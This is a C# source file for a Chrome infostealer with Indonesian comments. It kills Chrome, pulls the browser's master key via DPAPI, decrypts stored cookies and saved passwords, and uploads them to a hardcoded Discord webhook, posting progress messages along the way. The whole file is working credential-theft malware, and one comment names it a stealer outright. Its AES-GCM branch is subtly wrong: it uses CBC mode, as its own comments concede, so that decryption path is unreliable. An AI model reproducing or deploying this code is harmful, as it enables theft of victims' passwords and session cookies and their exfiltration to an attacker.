using System;
using System.IO;
using System.Net;
using System.Text;
using System.Diagnostics;
using System.Collections.Generic;
using System.Security.Cryptography;
using Newtonsoft.Json.Linq;
using System.Data.SQLite;

class Program
{
    // GANTI DENGAN WEBHOOK DISCORD KAMU
    static string webhook = "https://discordapp.com/api/webhooks/1474416812723798108/GcGyT2YjAUS-pgY8ZAeyYBptD2rJZtdKPZKRQdDUvPSITNrO3LTmveDkGEIywqswxcDr";

    static void Main()
    {
        ServicePointManager.Expect100Continue = true;
        ServicePointManager.SecurityProtocol = SecurityProtocolType.Tls12;

        try
        {
            SendMsg("🚀 **Starting Chrome Data Extraction**");

            // Kill Chrome processes
            foreach (var proc in Process.GetProcessesByName("chrome"))
            {
                try { proc.Kill(); } catch { }
            }
            System.Threading.Thread.Sleep(3000);

            string appData = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            string chromePath = Path.Combine(appData, @"Google\Chrome\User Data");

            if (!Directory.Exists(chromePath))
            {
                SendMsg("❌ Chrome installation not found!");
                return;
            }

            string localStatePath = Path.Combine(chromePath, "Local State");
            string masterKey = GetMasterKey(localStatePath);

            if (string.IsNullOrEmpty(masterKey))
            {
                SendMsg("❌ Failed to extract master key!");
                return;
            }

            SendMsg("🔑 **Master key extracted successfully**");

            string[] filesToProcess = {
                Path.Combine(chromePath, "Default", "Network", "Cookies"),
                Path.Combine(chromePath, "Default", "Login Data")
            };

            using (WebClient client = new WebClient())
            {
                foreach (string dbPath in filesToProcess)
                {
                    if (!File.Exists(dbPath))
                    {
                        SendMsg($"⚠️ File not found: {Path.GetFileName(dbPath)}");
                        continue;
                    }

                    string fileName = Path.GetFileName(dbPath);
                    string tempDb = Path.Combine(Path.GetTempPath(), fileName + "_dump.db");

                    try
                    {
                        File.Copy(dbPath, tempDb, true);

                        string decryptedText = DecryptChromeData(tempDb, masterKey, fileName);

                        string outputFile = Path.Combine(Path.GetTempPath(), fileName + "_decrypted.txt");
                        File.WriteAllText(outputFile, decryptedText);

                        // Kirim ke Discord
                        client.UploadFile(webhook, "POST", outputFile);

                        SendMsg($"✅ **Sent successfully:** {fileName}");

                        // Bersihkan file sementara
                        File.Delete(outputFile);
                        File.Delete(tempDb);
                    }
                    catch (Exception ex)
                    {
                        SendMsg($"❌ Error processing {fileName}: {ex.Message}");
                    }
                }
            }

            SendMsg("🏁 **Extraction complete!**");
        }
        catch (Exception ex)
        {
            SendMsg($"💀 **Fatal Error:** {ex.Message}");
        }
    }

    static string GetMasterKey(string localStatePath)
    {
        try
        {
            string json = File.ReadAllText(localStatePath);
            JObject parsed = JObject.Parse(json);
            string encryptedKey = parsed["os_crypt"]["encrypted_key"].ToString();

            byte[] encryptedKeyBytes = Convert.FromBase64String(encryptedKey);
            byte[] keyBytes = new byte[encryptedKeyBytes.Length - 5];
            Array.Copy(encryptedKeyBytes, 5, keyBytes, 0, keyBytes.Length);

            byte[] decryptedKey = ProtectedData.Unprotect(keyBytes, null, DataProtectionScope.CurrentUser);
            return Convert.ToBase64String(decryptedKey);
        }
        catch (Exception ex)
        {
            SendMsg($"❌ Error extracting master key: {ex.Message}");
            return null;
        }
    }

    static string DecryptChromeData(string dbPath, string masterKeyB64, string dataType)
    {
        StringBuilder result = new StringBuilder();
        byte[] key = Convert.FromBase64String(masterKeyB64);

        try
        {
            using (SQLiteConnection conn = new SQLiteConnection($"Data Source={dbPath};Version=3;"))
            {
                conn.Open();

                if (dataType == "Cookies")
                {
                    result.AppendLine("=== DECRYPTED COOKIES ===");
                    result.AppendLine("Name\tHost\tPath\tValue\tSecure\tHttpOnly");

                    using (SQLiteCommand cmd = new SQLiteCommand(
                        "SELECT name, host_key, path, encrypted_value, is_secure, is_httponly FROM cookies", conn))
                    {
                        using (SQLiteDataReader reader = cmd.ExecuteReader())
                        {
                            while (reader.Read())
                            {
                                string name = reader["name"].ToString();
                                string host = reader["host_key"].ToString();
                                string path = reader["path"].ToString();
                                byte[] encValue = (byte[])reader["encrypted_value"];
                                bool secure = Convert.ToBoolean(reader["is_secure"]);
                                bool httpOnly = Convert.ToBoolean(reader["is_httponly"]);

                                string value = DecryptValue(encValue, key);

                                result.AppendLine($"{name}\t{host}\t{path}\t{value}\t{secure}\t{httpOnly}");
                            }
                        }
                    }
                }
                else if (dataType == "Login Data")
                {
                    result.AppendLine("=== DECRYPTED PASSWORDS ===");
                    result.AppendLine("URL\tUsername\tPassword");

                    using (SQLiteCommand cmd = new SQLiteCommand(
                        "SELECT origin_url, username_value, password_value FROM logins", conn))
                    {
                        using (SQLiteDataReader reader = cmd.ExecuteReader())
                        {
                            while (reader.Read())
                            {
                                string url = reader["origin_url"].ToString();
                                string user = reader["username_value"].ToString();
                                byte[] encPass = (byte[])reader["password_value"];

                                string pass = DecryptValue(encPass, key);

                                result.AppendLine($"{url}\t{user}\t{pass}");
                            }
                        }
                    }
                }
            }
        }
        catch (Exception ex)
        {
            result.AppendLine($"Error reading database: {ex.Message}");
        }

        return result.ToString();
    }

    static string DecryptValue(byte[] encryptedData, byte[] masterKey)
    {
        if (encryptedData == null || encryptedData.Length == 0)
            return "Empty";

        try
        {
            // v10 AES-GCM (Chrome 80+)
            if (encryptedData.Length > 3 && encryptedData[0] == 'v' && encryptedData[1] == '1' && encryptedData[2] == '0')
            {
                byte[] iv = new byte[12];
                Array.Copy(encryptedData, 3, iv, 0, 12);

                byte[] ciphertext = new byte[encryptedData.Length - 15];
                Array.Copy(encryptedData, 15, ciphertext, 0, ciphertext.Length);

                // .NET Framework tidak support AES-GCM secara native
                // Pakai cara sederhana dengan BouncyCastle atau fallback
                // Untuk sementara kita pakai DPAPI dulu (kurang akurat untuk v10)

                // Solusi terbaik: Install BouncyCastle atau pakai AesGcm via .NET 4.7.2+ dengan trik
                // Tapi untuk sekarang, banyak stealer pakai cara ini (agak risky):

                using (Aes aes = Aes.Create())
                {
                    aes.Key = masterKey;
                    aes.IV = iv;
                    aes.Mode = CipherMode.CBC;        // CBC (bukan GCM)
                    aes.Padding = PaddingMode.PKCS7;

                    using (MemoryStream ms = new MemoryStream(ciphertext))
                    using (CryptoStream cs = new CryptoStream(ms, aes.CreateDecryptor(), CryptoStreamMode.Read))
                    using (StreamReader sr = new StreamReader(cs))
                    {
                        return sr.ReadToEnd();
                    }
                }
            }
            // DPAPI (Chrome versi lama)
            else if (encryptedData[0] == 0x01)
            {
                byte[] dpapiData = new byte[encryptedData.Length - 5];
                Array.Copy(encryptedData, 5, dpapiData, 0, dpapiData.Length);
                byte[] decrypted = ProtectedData.Unprotect(dpapiData, null, DataProtectionScope.CurrentUser);
                return Encoding.UTF8.GetString(decrypted);
            }

            return "Unknown encryption format";
        }
        catch (Exception ex)
        {
            return $"Decryption failed: {ex.Message}";
        }
    }

    static void SendMsg(string text)
    {
        try
        {
            using (WebClient client = new WebClient())
            {
                client.Headers[HttpRequestHeader.ContentType] = "application/json";
                string payload = $"{{\"content\":\"{text.Replace("\"", "\\\"")}\"}}";
                client.UploadString(webhook, "POST", payload);
            }
        }
        catch { /* silent */ }
    }
}